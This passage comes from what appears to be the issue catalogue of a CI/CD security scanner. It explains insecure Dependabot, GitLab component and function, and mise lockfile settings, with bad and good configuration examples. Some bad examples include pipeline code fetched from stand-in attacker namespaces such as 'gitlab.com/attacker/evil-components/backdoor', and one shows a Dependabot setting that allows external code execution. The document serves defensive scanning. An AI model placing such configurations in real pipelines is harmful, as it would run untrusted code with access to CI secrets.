      badExampleCaption: "Token in `secrets.PYPI_API_TOKEN` lives until it's manually rotated.",
      goodExample: `# .github/workflows/pypi.yml: ✅ OIDC trusted publishing
permissions:
  id-token: write
  contents: read
jobs:
  publish:
    runs-on: ubuntu-latest
    environment: pypi   # required for trusted publishers
    steps:
      - uses: pypa/gh-action-pypi-publish@76f52bc884231f62b9a034ebfe128415bbaabdfc # v1.12.4`,
      goodExampleCaption: "Each publish gets a fresh OIDC token; no long-lived secret to leak.",
      tips: [
        "PyPI: register a trusted publisher at https://pypi.org/manage/account/publishing/.",
        "npm: enable trusted publishers under the package's Settings > OIDC.",
        "This control also judges references pulled in by a composite action or a called workflow, at the same severity, with the chain in the message and a link to the container. See [Nested references](/docs/cli/github#nested-references).",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-712", "ISSUE-302"],
    },
  },

  "ISSUE-901": {
    code: "ISSUE-901",
    github: {
      title: "dependabot.yml re-enables insecure external execution",
      category: "Repository hygiene",
      severity: "critical",
      controlName: "dependabot.yml must not re-enable insecure external execution",
      controlConfigKey: "dependabotMustNotAllowInsecureExternalCodeExecution",
      description:
        "The repository's `.github/dependabot.yml` opts into `insecure-external-code-execution: allow` for one or more ecosystems.",
      impact:
        "Allowing external code execution during dependency resolution lets a compromised registry (PyPI typosquat, npm package takeover) execute code in your CI under Dependabot's permissions.",
      remediation:
        "Set `insecure-external-code-execution: deny` (the default) or remove the flag entirely.",
      badExample: `# .github/dependabot.yml: ❌ External exec allowed
version: 2
updates:
  - package-ecosystem: pip
    directory: /
    schedule:
      interval: weekly
    insecure-external-code-execution: allow`,
      badExampleCaption: "A compromised PyPI package's setup.py runs in Dependabot's update job.",
      goodExample: `# .github/dependabot.yml: ✅ Deny external exec (default)
version: 2
updates:
  - package-ecosystem: pip
    directory: /
    schedule:
      interval: weekly
    # insecure-external-code-execution omitted (defaults to deny)`,
      goodExampleCaption: "Dependency resolution stays sandboxed.",
      tips: [
        "Pair with ISSUE-902 to keep the cooldown window short and ISSUE-903 to keep the tool present at all.",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-902", "ISSUE-903", "ISSUE-214"],
    },
  },

  "ISSUE-902": {
    code: "ISSUE-902",
    github: {
      title: "dependabot.yml update ecosystem has no cooldown",
      category: "Repository hygiene",
      severity: "low",
      controlName: "dependabot.yml update ecosystems should have a cooldown",
      controlConfigKey: "dependabotEcosystemsMustHaveCooldown",
      description:
        "A `.github/dependabot.yml` ecosystem entry has no `cooldown:` window. Dependabot opens an update PR as soon as a new version exists upstream.",
      impact:
        "Without a cooldown, a poisoned package version reaches your dependency tree before community advisories are published. The typical detection-to-yank window on PyPI / npm is 24–72 hours, so a cooldown of `7d` skips that risk window entirely.",
      remediation:
        "Add `cooldown:` (with a `default-days: 7` or per-update-type configuration) to every ecosystem in `dependabot.yml`.",
      badExample: `# .github/dependabot.yml: ❌ No cooldown
version: 2
updates:
  - package-ecosystem: npm
    directory: /
    schedule:
      interval: weekly`,
      badExampleCaption: "Dependabot proposes a bump within minutes of any upstream release.",
      goodExample: `# .github/dependabot.yml: ✅ 7-day cooldown
version: 2
updates:
  - package-ecosystem: npm
    directory: /
    schedule:
      interval: weekly
    cooldown:
      default-days: 7
      semver-major-days: 14`,
      goodExampleCaption: "Major bumps wait 14 days; minor/patch wait 7.",
      tips: [
        "Renovate has the same feature under `minimumReleaseAge`; the defense is comparable.",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-901", "ISSUE-903", "ISSUE-214"],
    },
  },

  "ISSUE-903": {
    code: "ISSUE-903",
    github: {
      title: "Repository has workflows but no dependency update tool",
      category: "Repository hygiene",
      severity: "medium",
      controlName: "Repository should have a dependency update tool",
      controlConfigKey: "repositoriesMustConfigureDependencyUpdates",
      description:
        "The repository runs workflows but has no `.github/dependabot.yml`, no Renovate configuration, and no third-party equivalent.",
      impact:
        "Manual upgrade flows leave known-vulnerable dependencies in CI for the longest possible time. Plumber's other rules surface vulnerable actions (ISSUE-703) and stale pins (ISSUE-709). Without an updater, you have no path to apply those updates routinely.",
      remediation:
        "Add `.github/dependabot.yml` with at least the `github-actions` ecosystem (cheap, high-signal). Add language ecosystems (`pip`, `npm`, `bundler`) as the repo's languages.",
      badExample: `# .github/dependabot.yml: ❌ File missing entirely
`,
      badExampleCaption: "Repo has workflows but no automation to bump action SHAs or language deps.",
      goodExample: `# .github/dependabot.yml: ✅ Minimal start
version: 2
updates:
  - package-ecosystem: github-actions
    directory: /
    schedule:
      interval: weekly
    cooldown:
      default-days: 7
  - package-ecosystem: npm
    directory: /
    schedule:
      interval: weekly
    cooldown:
      default-days: 7`,
      goodExampleCaption: "GitHub Actions + npm covered; weekly cadence with cooldown.",
      tips: [
        "If you prefer Renovate, configure it via `renovate.json`; Plumber recognises both.",
        "`github-actions` ecosystem auto-bumps SHA pins (ISSUE-709) and version comments (ISSUE-708) for you.",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-701", "ISSUE-709", "ISSUE-901", "ISSUE-902"],
    },
  },

  "ISSUE-904": {
    code: "ISSUE-904",
    github: {
      title: "Repository has workflows but no SAST scanner",
      category: "Repository hygiene",
      severity: "low",
      controlName: "Repository should run a SAST scanner",
      controlConfigKey: "repositoriesMustRunSAST",
      description:
        "The repository has workflows but none of them runs a SAST scanner (CodeQL, Semgrep, SonarQube, Snyk Code, etc.).",
      impact:
        "SAST in CI catches a meaningful fraction of pre-merge defects (auth bugs, injection patterns, unsafe deserialisation) for one of the lowest CI-minute costs available. Skipping it removes a cheap gate that ships value every week.",
      remediation:
        "Add a SAST job. GitHub's CodeQL is free for public repos and most plan tiers; Semgrep OSS is a free alternative on private repos.",
      badExample: `# .github/workflows/: ❌ Build + test only, no SAST
ci.yml         (build + lint)
test.yml       (pytest)
release.yml    (publish)`,
      badExampleCaption: "No SAST scanner anywhere in the workflows directory.",
      goodExample: `# .github/workflows/codeql.yml: ✅ CodeQL on push + weekly
name: CodeQL
on:
  push:
    branches: [main]
  pull_request:
    branches: [main]
  schedule:
    - cron: "0 0 * * 1"
permissions:
  security-events: write
  contents: read
jobs:
  analyze:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - uses: github/codeql-action/init@4e828ff8d448a8a6e532957b1811f387a63867e8 # v3.27.6
        with:
          languages: python
      - uses: github/codeql-action/analyze@4e828ff8d448a8a6e532957b1811f387a63867e8 # v3.27.6`,
      goodExampleCaption: "CodeQL runs on every push and weekly on a schedule.",
      tips: [
        "CodeQL supports Python, JavaScript/TypeScript, Java, Go, C/C++, C#, Ruby, Swift, Kotlin.",
        "Plumber recognises `github/codeql-action`, `returntocorp/semgrep-action`, `snyk/actions/python`, etc. The list is extensible via config.",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-410", "ISSUE-905"],
    },
  },

  "ISSUE-905": {
    code: "ISSUE-905",
    github: {
      title: "Repository has no SECURITY.md",
      category: "Repository hygiene",
      severity: "low",
      controlName: "Repository should have a SECURITY.md policy",
      controlConfigKey: "repositoriesMustPublishSecurityPolicy",
      description:
        "The repository has workflows (suggesting it's an actively maintained project) but no `SECURITY.md` at the root, in `.github/`, or in `docs/`.",
      impact:
        "A documented security policy tells reporters where to send vulnerability disclosures. Without it, reporters drop CVE-class issues into public GitHub Issues, turning a private heads-up into a zero-day.",
      remediation:
        "Add a `SECURITY.md` describing the supported versions and a private contact (security advisory link, email).",
      badExample: `# Repository root: ❌ No security policy file anywhere
.github/
src/
README.md
LICENSE
# (no SECURITY.md)`,
      badExampleCaption: "External reporters have nowhere to file a private disclosure.",
      goodExample: `# SECURITY.md: ✅ Clear disclosure path

## Reporting a vulnerability

Please use GitHub's [private vulnerability reporting](https://github.com/my-org/my-repo/security/advisories/new)
or email security@my-org.example. We aim to acknowledge within 48 hours.

## Supported versions

| Version | Supported |
|---------|-----------|
| 2.x     | ✓         |
| 1.x     | ✗         |`,
      goodExampleCaption: "GitHub's private vulnerability reporting + email fallback.",
      tips: [
        "Enable Private Vulnerability Reporting under Settings > Code security and analysis.",
        "Plumber accepts `SECURITY.md` in repo root, `.github/`, or `docs/`.",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-904"],
    },
  },

  "ISSUE-414": {
    code: "ISSUE-414",
    gitlab: {
      title: "Components must come from authorized sources",
      category: "Pipeline Composition",
      severity: "high",
      fixDuration: "quick",
      controlName: "componentMustComeFromAuthorizedSources",
      controlConfigKey: "componentMustComeFromAuthorizedSources",
      productScope: "cli",
      description:
        "An `include: component:` reference is pulled from a source that is not trusted: not on an explicit allowlist, not under the scanned project's own namespace, not on the same GitLab instance (when that trust is enabled), and not one of GitLab's official namespaces on gitlab.com (when that trust is enabled).",
      impact:
        "Components run arbitrary code with the job's full context — variables, secrets, and CI_JOB_TOKEN. This is the GitLab analogue of a GitHub Actions \"pwn request\": an untrusted component source is a direct supply-chain entry point into every pipeline that includes it.",
      remediation:
        "Include components only from a trusted source: add the source to `trustedComponents`, or rely on `trustSameGroupComponents` / `trustSameInstanceComponents` if it already lives in your own namespace or instance, or on `trustGitlabOfficialComponents` for GitLab's official `gitlab.com/components/*` and `gitlab.com/gitlab-org/*` components.",
      badExample: `include:
  - component: gitlab.com/attacker/evil-components/backdoor@1.0.0

build:
  script:
    - echo build`,
      badExampleCaption: "Component pulled from an untrusted external namespace",
      goodExample: `include:
  - component: $CI_SERVER_FQDN/$CI_PROJECT_PATH/secret-detection@1.0.0

build:
  script:
    - echo build`,
      goodExampleCaption: "Component trusted: lives under the project's own namespace",
      tips: [
        "trustSameGroupComponents (default true) trusts components under the scanned project's own root namespace.",
        "trustSameInstanceComponents (default true) trusts any component on the same GitLab instance. It is ignored on gitlab.com, where Plumber always turns it off because every gitlab.com user shares that instance.",
        "trustGitlabOfficialComponents (default true) trusts GitLab's curated gitlab.com/components/* and gitlab.com/gitlab-org/* namespaces. Only the literal gitlab.com host matches, not a same-named namespace on a self-hosted instance.",
        "Add third-party components you rely on to trustedComponents as an explicit allowlist (wildcards and $VAR/${VAR} notation supported).",
        "Hosts and namespaces compare case-insensitively, as GitLab resolves them: gitlab.com/MyGroup/x is the same namespace as gitlab.com/mygroup/x.",
        "A source with a . or .. path segment (also percent-encoded) is never trusted, even when it starts with your own namespace or an allowlisted prefix.",
        "Plumber's own CI/CD component (gitlab.com/getplumber/plumber/plumber) is trusted by default: the shipped trustedComponents list carries gitlab.com/getplumber/*.",
      ],
      relatedCodes: ["ISSUE-415"],
    },
  },

  "ISSUE-415": {
    code: "ISSUE-415",
    gitlab: {
      title: "Functions must come from authorized sources",
      category: "Pipeline Composition",
      severity: "high",
      fixDuration: "quick",
      controlName: "functionMustComeFromAuthorizedSources",
      controlConfigKey: "functionMustComeFromAuthorizedSources",
      productScope: "cli",
      description:
        "A `run:` step function reference (the `func:` keyword, or the deprecated `step:` alias) is pulled from a source that is not trusted: not on an explicit allowlist and not under the scanned project's own namespace (when that trust is enabled).",
      impact:
        "Functions run arbitrary code with the job's full context, the same supply-chain exposure as CI/CD components (ISSUE-414). An untrusted function source lets an attacker-controlled namespace execute code inside the pipeline's trust boundary.",
      remediation:
        "Reference functions only from a trusted source: add the source to `trustedFunctions`, or rely on `trustSameGroupFunctions` if it already lives in your own namespace.",
      badExample: `build:
  run:
    - name: say_hi
      func: registry.gitlab.com/attacker/evil/backdoor:1`,
      badExampleCaption: "Function pulled from an untrusted external namespace",
      goodExample: `build:
  run:
    - name: say_hi
      func: registry.gitlab.com/my-group/my-project/echo:1
      inputs:
        message: "Hi Sally!"`,
      goodExampleCaption: "Function trusted: lives under the project's own namespace",
      tips: [
        "trustSameGroupFunctions (default true) trusts functions under the project's own root namespace, hosted on the scanned instance's container registry (the supported OCI form, e.g. registry.gitlab.com) or its web host (the deprecated git form).",
        "trustedFunctions is empty by default. The runner does not expand $VAR in a func: reference, so list literal hosts and paths. A pattern that references a $CI_* variable is rejected when the pipeline redefines that variable: globally, on the job, or through extends:.",
        "The structured forms are checked like their string equivalents: func: {git: {url, rev, dir, file}} as url/-/dir/file@rev, and func: {oci: {registry, repository, tag}} as registry/repository:tag. A func: value Plumber cannot read is reported, never skipped.",
        "Hosts and namespaces compare case-insensitively, and a reference with a . or .. path segment is never trusted.",
        "A deprecated reference form (step: instead of func:, or a deprecated git-repository ref) is tracked separately as a terminal stat — it does not by itself trigger this control.",
        "Local (filesystem-path) function references and GitLab built-in functions (builtin://...) are always out of scope.",
      ],
      relatedCodes: ["ISSUE-414"],
    },
  },
  // ---------------------------------------------------------------------------
  // mise-en-place (CTRL-1001): ISSUE-1001 to ISSUE-1019. The control does not
  // depend on the provider, so each code shows the same content on both tabs.
  // ---------------------------------------------------------------------------

  "ISSUE-1001": miseIssue("ISSUE-1001", {
    title: "mise: tools are declared and the lockfile is not committed",
    severity: "high",
    description:
      "A mise config file declares tools in `[tools]`, but the lockfile mise writes them to (`mise.lock`, or `mise.<env>.lock` for `mise.<env>.toml`) is not committed.",
    impact:
      "Without a lockfile, every `mise install` resolves versions and download URLs at install time, so CI can install a different build than the one that was reviewed, and nothing checks the downloaded bytes against a recorded checksum.",
    remediation:
      "Turn lockfiles on with `[settings] lockfile = true` in the config, run `mise lock`, and commit the lockfile. Install in CI with `mise install --locked` (or `jdx/mise-action`, which adds it when a lockfile exists).",
    badExample: `# mise.toml: ❌ no mise.lock committed next to it
[tools]
terraform = "1.9.8"`,
    badExampleCaption: "The version is pinned, but its download URL and checksum are resolved on every install.",
    goodExample: `# mise.toml: ✅ lockfile on, mise.lock committed
[settings]
lockfile = true

[tools]
terraform = "1.9.8"

# then: mise lock && git add mise.lock
# in CI: mise install --locked`,
    goodExampleCaption: "`mise.lock` records the URL and checksum of each platform, and `--locked` installs only what it records.",
    tips: [
      "Each config pairs with the lockfile next to it: `mise.toml` with `mise.lock`, `mise.<env>.toml` with `mise.<env>.lock`, a `conf.d/` fragment with the `mise.lock` of the directory holding `conf.d/`. With `[monorepo] lockfile = true` in the root config, subproject configs pair with the root lockfiles.",
      "Every committed mise config is checked, in any directory. `.git`, `node_modules`, `vendor` and hidden directories other than `.config` and `.mise` are skipped.",
      "List a fixture directory in `exemptPaths` (for example `examples/**`) when its configs are not meant to be locked.",
    ],
    relatedCodes: ["ISSUE-1002", "ISSUE-1003", "ISSUE-1018"],
  }),

  "ISSUE-1002": miseIssue("ISSUE-1002", {
    title: "mise: lockfiles are turned off",
    severity: "high",
    description:
      "A mise config sets `[settings] lockfile = false`. mise then never reads or writes a lockfile for the project.",
    impact:
      "Tool versions and downloads are resolved at install time on every machine and in CI, with no recorded checksum to check them against.",
    remediation:
      "Remove `lockfile = false` (or set it to `true`), run `mise lock`, and commit the lockfile.",
    badExample: `# mise.toml: ❌ lockfiles turned off
[settings]
lockfile = false

[tools]
node = "24.11.1"`,
    badExampleCaption: "mise ignores any lockfile for this config and every config below it.",
    goodExample: `# mise.toml: ✅ lockfiles on
[settings]
lockfile = true

[tools]
node = "24.11.1"`,
    goodExampleCaption: "Run `mise lock` and commit `mise.lock`.",
    tips: [
      "`lockfile = false` applies to every config below it that does not set `lockfile` itself, as mise applies it. The finding is raised once, on the config that sets it.",
      "A subproject that inherits the setting is reported on its own only when the config that sets it is under `exemptPaths`.",
    ],
    relatedCodes: ["ISSUE-1001", "ISSUE-1003"],
  }),

  "ISSUE-1003": miseIssue("ISSUE-1003", {
    title: "mise: a tool is not locked",
    severity: "high",
    description:
      "A tool request in a mise config has no entry in the lockfile whose `specifiers` contain that request: the lockfile is stale or incomplete. The same finding is raised when Plumber cannot read the request statically (a `{{ ... }}` template, an unquoted version) or when the lockfile uses format 0, which records no `specifiers`.",
    impact:
      "mise resolves the tool at install time, outside the lockfile. When Plumber cannot prove a tool is locked, it does not pass it.",
    remediation:
      "Run `mise lock` and commit the updated lockfile. For a format 0 lockfile, run `mise lock --upgrade` to move it to the current format. Replace a templated version with a literal one, or list the tool in `exemptPackages` if the exception is intentional.",
    badExample: `# mise.toml: ❌ jq was added after the last mise lock
[tools]
terraform = "1.9.8"
"aqua:jqlang/jq" = "1.7.1"   # no entry in mise.lock`,
    badExampleCaption: "The lockfile is stale: `jq` is installed without a recorded URL or checksum.",
    goodExample: `# ✅ run mise lock after changing [tools], commit both files
mise lock
git add mise.toml mise.lock`,
    goodExampleCaption: "Every request now has a lock entry whose `specifiers` contain it.",
    tips: [
      "A request Plumber cannot read statically is also reported by the versions check as ISSUE-1012.",
      "When the lockfile check runs, a missing lock entry is reported here (or as ISSUE-1001), and the sources check does not report it again as ISSUE-1013.",
    ],
    relatedCodes: ["ISSUE-1001", "ISSUE-1008", "ISSUE-1012", "ISSUE-1013"],
  }),

  "ISSUE-1004": miseIssue("ISSUE-1004", {
    title: "mise: a tool is locked without a checksum",
    severity: "high",
    description:
      "A platform entry of `mise.lock` records a download URL but no `checksum`.",
    impact:
      "mise cannot verify that the bytes it downloads are the ones that were locked, so a release asset replaced upstream (a re-published GitHub release, a compromised mirror) is installed without notice.",
    remediation:
      "Run `mise lock` so mise records the checksum, and prefer a backend that publishes checksums (aqua, core tools). If the source publishes none, list the tool in `exemptPackages` once you have reviewed it.",
    badExample: `# mise.lock: ❌ url but no checksum
[[tools."github:my-org/cli"]]
version = "2.0.0"
backend = "github:my-org/cli"

[tools."github:my-org/cli".platforms.linux-x64]
url = "https://github.com/my-org/cli/releases/download/v2.0.0/cli-linux-x64.tar.gz"`,
    badExampleCaption: "Any file served at that URL is installed.",
    goodExample: `# mise.lock: ✅ url and checksum
[tools."github:my-org/cli".platforms.linux-x64]
url = "https://github.com/my-org/cli/releases/download/v2.0.0/cli-linux-x64.tar.gz"
checksum = "sha256:4f2d…"`,
    goodExampleCaption: "mise rejects a download whose checksum differs.",
    tips: [
      "The check runs while `requireChecksums` is on, which is the default.",
      "A lock entry with no URL and no checksum at all is ISSUE-1018.",
    ],
    relatedCodes: ["ISSUE-1018", "ISSUE-1005", "ISSUE-1006"],
  }),

  "ISSUE-1005": miseIssue("ISSUE-1005", {
    title: "mise: a tool is locked with an untrusted provenance",
    severity: "medium",
    description:
      "A platform entry of `mise.lock` records a provenance of a kind that is not in `trustedProvenance`.",
    impact:
      "mise verifies a download against the provenance its lockfile records, so a kind you do not trust is the only proof of who built the tool.",
    remediation:
      "Lock the tool from a source that publishes a trusted provenance (`mise lock` records it), add the kind to `trustedProvenance` once you have reviewed it, or list the tool in `exemptPackages`.",
    tips: [
      "`trustedProvenance` defaults to every kind mise records: `slsa`, `github-attestations`, `cosign` and `minisign`. Narrow it to fail on the kinds you do not accept.",
    ],
    relatedCodes: ["ISSUE-1006", "ISSUE-1004"],
  }),

  "ISSUE-1006": miseIssue("ISSUE-1006", {
    title: "mise: a tool is locked without a provenance",
    severity: "medium",
    description:
      "A download locked in `mise.lock` comes from a backend listed in `requireProvenance`, but its platform entry records no `provenance` (SLSA, cosign, minisign or GitHub attestations).",
    impact:
      "The checksum only proves the bytes did not change after locking; provenance proves who built them.",
    remediation:
      "Run `mise lock` with a mise version that records provenance, use a source that publishes it, or remove the backend from `requireProvenance`.",
    tips: [
      "`requireProvenance` is empty by default, so the check only runs for the backends you list (globs allowed, for example `aqua:*`).",
    ],
    relatedCodes: ["ISSUE-1005", "ISSUE-1004"],
  }),

  "ISSUE-1007": miseIssue("ISSUE-1007", {
    title: "mise: a required platform is not locked",
    severity: "low",
    description:
      "A tool that locks per-platform downloads has no entry for a platform listed in `requiredPlatforms`.",
    impact:
      "CI or developers on that platform resolve the download at install time, outside the lockfile.",
    remediation:
      "Run `mise lock --platform <platform>` for the missing platforms (or set `lockfile_platforms`) and commit the lockfile.",
    goodExample: `# ✅ lock every platform your runners and developers use
mise lock --platform linux-x64,linux-arm64,macos-arm64`,
    goodExampleCaption: "Each platform gets its own URL and checksum in `mise.lock`.",
    tips: [
      "`requiredPlatforms` is empty by default, so the check only runs once you list platforms.",
    ],
    relatedCodes: ["ISSUE-1018"],
  }),

  "ISSUE-1008": miseIssue("ISSUE-1008", {
    title: "mise: the lockfile format is older than the minimum",
    severity: "low",
    description:
      "The lockfile's `lockfile_version` is older than `minimumLockfileVersion`.",
    impact:
      "Older formats record less: format 0 has no `specifiers`, so it cannot prove which request a locked version belongs to.",
    remediation:
      "Run `mise lock --upgrade` to move the lockfile to the current format, and commit it.",
    tips: [
      "`minimumLockfileVersion` is unset by default. A format 0 lockfile is still reported by ISSUE-1003, since it cannot prove any tool is locked.",
    ],
    relatedCodes: ["ISSUE-1003"],
  }),

  "ISSUE-1009": miseIssue("ISSUE-1009", {
    title: "mise: a tool is declared in asdf's .tool-versions",
    severity: "medium",
    description:
      "A tool is declared in a `.tool-versions` file and in no mise config of the same directory.",
    impact:
      "mise reads `.tool-versions` but never locks it, so the tool's version and download are resolved at install time.",
    remediation:
      "Move the tool to the `[tools]` table of `mise.toml`, run `mise lock`, and commit the lockfile.",
    badExample: `# .tool-versions: ❌ read by mise, never locked
nodejs 24.11.1
terraform 1.9.8`,
    badExampleCaption: "Neither tool can be locked.",
    goodExample: `# mise.toml: ✅ the same tools, lockable
[tools]
node = "24.11.1"
terraform = "1.9.8"`,
    goodExampleCaption: "Run `mise lock`, commit `mise.lock`, and delete `.tool-versions`.",
    tips: [
      "An asdf plugin name that mise reads as one of its tools (`nodejs` for `node`, `golang` for `go`) counts as that tool, so a tool declared in both files is not reported.",
      "`.tool-versions` is read for this code only, so only when the lockfile check runs.",
      "Idiomatic version files (`.nvmrc`, `.node-version`, `.python-version` and the like) are not read.",
    ],
    relatedCodes: ["ISSUE-1001"],
  }),

  "ISSUE-1010": miseIssue("ISSUE-1010", {
    title: "mise: the repository has no mise config",
    severity: "medium",
    description:
      "`mise.required` is set, and the repository commits no mise config outside `exemptPaths`. A `.tool-versions` file alone does not count.",
    impact:
      "The tools CI installs are not declared, locked or checked with mise.",
    remediation:
      "Declare the tools CI uses in a `mise.toml`, run `mise lock`, and commit both files. Remove `required` if this repository does not use mise.",
    goodExample: `# mise.toml: ✅ the tools CI runs, declared and locked
[settings]
lockfile = true

[tools]
terraform = "1.9.8"
"aqua:aquasecurity/trivy" = "0.58.1"`,
    goodExampleCaption: "Commit it with the `mise.lock` that `mise lock` writes.",
    tips: [
      "`required` is `false` by default: this code is raised only for organizations that make mise mandatory.",
    ],
    relatedCodes: ["ISSUE-1001"],
  }),

  "ISSUE-1011": miseIssue("ISSUE-1011", {
    title: "mise: a tool uses a forbidden version",
    severity: "high",
    description:
      "A tool request in a mise config matches a pattern of `forbiddenVersions` (`latest`, `lts`, `stable`, `nightly`, `prefix:`, `system`, ...).",
    impact:
      "The lockfile may still pin a version, but the next `mise lock --bump`, `mise upgrade` or regenerated lockfile moves it with no change in the config, so the version is never reviewed where people review it.",
    remediation:
      "Write an exact version in the config (`terraform = \"1.9.8\"`), run `mise lock`, and commit both files, or list the tool in `exemptPackages` if the exception is intentional.",
    badExample: `# mise.toml: ❌ moving versions
[tools]
terraform = "latest"
node = "lts"`,
    badExampleCaption: "A lockfile refresh changes what CI installs without a reviewed change to `mise.toml`.",
    goodExample: `# mise.toml: ✅ exact versions
[tools]
terraform = "1.9.8"
node = "24.11.1"`,
    goodExampleCaption: "A version change is a diff in `mise.toml` that someone reviews.",
    tips: [
      "The default list does not catch a bare major such as `node = \"24\"`, which mise resolves to the newest `24.x` when it locks.",
      "`ref:*` is left out on purpose: a ref pinned to a commit SHA cannot move. Add `ref:*` to forbid every git ref, branches and tags included.",
      "The versions check reads no lockfile, so it runs even when the lockfile check is off.",
    ],
    relatedCodes: ["ISSUE-1012"],
  }),

  "ISSUE-1012": miseIssue("ISSUE-1012", {
    title: "mise: a tool version cannot be read statically",
    severity: "high",
    description:
      "A tool request in a mise config is a template (`{{ env.NODE_VERSION }}`), is empty, or is not a quoted string (`node = 24`, which mise rejects).",
    impact:
      "Plumber reads files and never runs mise, so it cannot tell which version is requested or check it against `forbiddenVersions`: it reports the request instead of passing it.",
    remediation:
      "Write the version as a quoted literal (`node = \"24.11.1\"`), run `mise lock`, and commit both files. List the tool in `exemptPackages` if the version has to come from the environment.",
    badExample: `# mise.toml: ❌ versions Plumber cannot read
[tools]
node = "{{ env.NODE_VERSION }}"
go = 1.23`,
    badExampleCaption: "The template depends on the environment; the unquoted number is rejected by mise.",
    goodExample: `# mise.toml: ✅ quoted literals
[tools]
node = "24.11.1"
go = "1.23.4"`,
    goodExampleCaption: "Both requests can be checked and locked.",
    tips: [
      "When the lockfile check runs, the same request is also reported as not locked (ISSUE-1003).",
    ],
    relatedCodes: ["ISSUE-1011", "ISSUE-1003"],
  }),

  "ISSUE-1013": miseIssue("ISSUE-1013", {
    title: "mise: a tool is not trusted",
    severity: "high",
    description:
      "A tool in a mise config matches no pattern of `trustedTools`. The pattern is matched against the tool's full mise name: its key when it names a backend (`aqua:jqlang/jq`, `github:org/repo`), or the backend its `mise.lock` entry records for a shorthand (`terraform`).",
    impact:
      "The backend decides where mise downloads the tool from and how it verifies it. A shorthand with no lock entry can't be traced to a backend, so it is reported too.",
    remediation:
      "Install the tool from a trusted backend (for example `aqua:` or a core tool), add it to `trustedTools` once you have reviewed it, or list it in `exemptPackages`.",
    badExample: `# mise.toml: ❌ a tool from an unreviewed GitHub account
[tools]
"github:someone/tool" = "1.2.3"`,
    badExampleCaption: "With `trustedTools: [\"core:*\", \"aqua:*\", \"github:my-org/*\"]`, this tool matches no pattern.",
    goodExample: `# mise.toml: ✅ the same tool from the aqua registry
[tools]
"aqua:someone/tool" = "1.2.3"`,
    goodExampleCaption: "aqua verifies checksums and, where published, provenance.",
    tips: [
      "The sources check is off by default: it runs once the `sources` block is written.",
      "A missing lock entry is reported once: by the lockfile check (ISSUE-1001 or ISSUE-1003) when it runs, by this code otherwise.",
      "An untrusted tool gets this code alone: its locked URLs (ISSUE-1014) and options (ISSUE-1016) are not judged.",
      "A committed `*.local.toml` is judged like any other config. `.tool-versions` is not judged here: ISSUE-1009 covers it.",
    ],
    relatedCodes: ["ISSUE-1014", "ISSUE-1015", "ISSUE-1016", "ISSUE-1003"],
  }),

  "ISSUE-1014": miseIssue("ISSUE-1014", {
    title: "mise: a locked download URL is not a trusted registry",
    severity: "high",
    description:
      "A platform entry of `mise.lock` records a download `url` that matches no pattern of `trustedRegistries`. Checked only when `trustedRegistries` is set.",
    impact:
      "That is the URL `mise install --locked` downloads, so a change to `mise.lock` alone can point a trusted tool at any host.",
    remediation:
      "Run `mise lock` from a trusted source so the lockfile records its URL, or add the registry to `trustedRegistries` once you operate or trust it.",
    badExample: `# mise.lock: ❌ a trusted tool downloaded from another host
[tools.terraform.platforms.linux-x64]
url = "https://downloads.example.net/terraform_1.9.8_linux_amd64.zip"
checksum = "sha256:…"`,
    badExampleCaption: "With `trustedRegistries: [\"https://releases.hashicorp.com/*\"]`, this URL is reported.",
    tips: [
      "Leave `trustedRegistries` out and locked URLs are not checked; `[]` trusts none.",
      "Only binary backends (aqua, github, gitlab, ubi, http) lock a URL: a go, npm, cargo or pip tool records none, so this code does not see its source.",
      "Mirror settings such as `go.download_mirror` or `node.mirror_url` are not read.",
    ],
    relatedCodes: ["ISSUE-1013", "ISSUE-1015"],
  }),

  "ISSUE-1015": miseIssue("ISSUE-1015", {
    title: "mise: a URL replacement is not trusted",
    severity: "high",
    description:
      "A mise config sets `[settings] url_replacements`, and a replacement URL matches no pattern of `trustedReplacement`.",
    impact:
      "mise sends the download to the replacement first, while `mise.lock` keeps the original URL, so the lockfile alone does not show where tools come from.",
    remediation:
      "Remove the replacement, or add its URL to `trustedReplacement` once you operate or trust the host.",
    badExample: `# mise.toml: ❌ downloads silently redirected
[settings.url_replacements]
"https://releases.hashicorp.com/" = "https://mirror.example.com/"`,
    badExampleCaption: "`mise.lock` still shows `releases.hashicorp.com`.",
    tips: [
      "Absent or `[]`, `trustedReplacement` trusts no replacement.",
      "A replacement set from the pipeline (`MISE_URL_REPLACEMENTS`) is not read yet.",
    ],
    relatedCodes: ["ISSUE-1014", "ISSUE-1013"],
  }),

  "ISSUE-1016": miseIssue("ISSUE-1016", {
    title: "mise: a tool option sets an untrusted URL",
    severity: "medium",
    description:
      "A trusted tool sets an option that changes where it is downloaded from, to a URL that matches no pattern of `trustedOptions`: `api_url` (a GitHub or GitLab server), `url` or `platforms.<platform>.url` (the asset itself), or a pip index (`registry_url`, `indexes`, `pipx_args`, `uvx_args`, `install_env`).",
    impact:
      "The tool is trusted by name but fetched from another host. `api_url` also turns off the github backend's attestation checks.",
    remediation:
      "Remove the option so the backend fetches from its own source, add the URL to `trustedOptions` if you operate it (a GitHub Enterprise server, an internal mirror), or list the tool in `exemptPackages` once reviewed.",
    badExample: `# mise.toml: ❌ a trusted tool pointed at another server
[tools]
"github:my-org/cli" = { version = "2.0.0", api_url = "https://ghe.example.com/api/v3" }`,
    badExampleCaption: "Reported unless `https://ghe.example.com/*` is in `trustedOptions`.",
    tips: [
      "For `pipx_args` and `uvx_args`, every URL in the arguments is judged on its own, whatever flag carries it (`--index-url`, `-i`, `--pip-args`, ...). An argument with no URL is not reported.",
      "The `install_env` variables checked are pip's, uv's (`UV_INDEX`, `UV_DEFAULT_INDEX`, `UV_EXTRA_INDEX_URL`, `UV_INDEX_URL`), Go's proxy and checksum database ones, and npm's registry, scoped ones included.",
      "`asset_pattern` is not reported: it picks an asset of the same release.",
    ],
    relatedCodes: ["ISSUE-1013", "ISSUE-1014"],
  }),

  "ISSUE-1017": miseIssue("ISSUE-1017", {
    title: "mise: a project misses required tasks",
    severity: "medium",
    description:
      "A mise project (a directory holding a mise config) does not declare the tasks `mise.tasks.required` asks for. Tasks count from `[tasks]` tables, TOML task files, executable files of the task directories, and parent directories, as `mise run` sees them.",
